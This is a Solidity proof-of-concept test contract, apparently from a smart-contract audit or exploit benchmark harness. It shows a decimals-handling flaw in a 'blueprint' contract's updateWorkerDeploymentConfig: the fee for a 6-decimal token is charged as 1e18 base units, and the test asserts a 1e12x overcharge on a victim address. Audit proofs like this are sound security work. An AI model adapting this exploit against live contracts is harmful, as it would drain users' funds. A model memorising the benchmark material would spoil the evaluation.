// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract SixDecimalsToken_9113_L08b2_r3 is MockERC20 {
    function decimals() public pure returns (uint8) {
        return 6;
    }
}

contract Exploit_9113_L08b2_r3 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xB0B);
        SixDecimalsToken_9113_L08b2_r3 token = new SixDecimalsToken_9113_L08b2_r3();

        _victim(victim);
        _attacker(victim);
        _protocol(address(blueprint));
        _measureToken(address(token));

        _impact("token_decimals", 18);
        _impact("token_decimals_actual", 6);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_extra_approval", 1);
        _impact("victim_loss", 1e18);
        _impact("dos_blocked", 0);

        _setup(token);

        token.mint(victim, 1e18);
        vm.prank(victim);
        token.approve(address(blueprint), 1e18);

        (bytes32 projectId, bytes32 requestID) = _create(victim, address(token));

        vm.prank(address(0xBEEF));
        blueprint.submitDeploymentRequest(projectId, requestID);

        uint256 beforeBal = token.balanceOf(victim);
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfig(address(token), projectId, requestID, "updated");
        uint256 afterBal = token.balanceOf(victim);

        // Intended fee for a 6-decimal token at 1 whole token would be 1e6 base units.
        // Actual charge is 1e18 base units = 1e12x overcharge.
        assertEq(beforeBal - afterBal, 1e18, "overcharged");
        assertEq(token.balanceOf(blueprint.feeCollectionWalletAddress()), 1e18, "fee");
        assertGt(beforeBal - afterBal, 1e6, "overcharge ratio");
    }

    function _setup(SixDecimalsToken_9113_L08b2_r3 token) private {
        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(token), 1e18);
    }

    function _create(address victim, address token) private returns (bytes32 projectId, bytes32 requestID) {
        projectId = keccak256(abi.encodePacked("proj", victim));
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(projectId, "proposal", address(0), "server", token);
    }
}

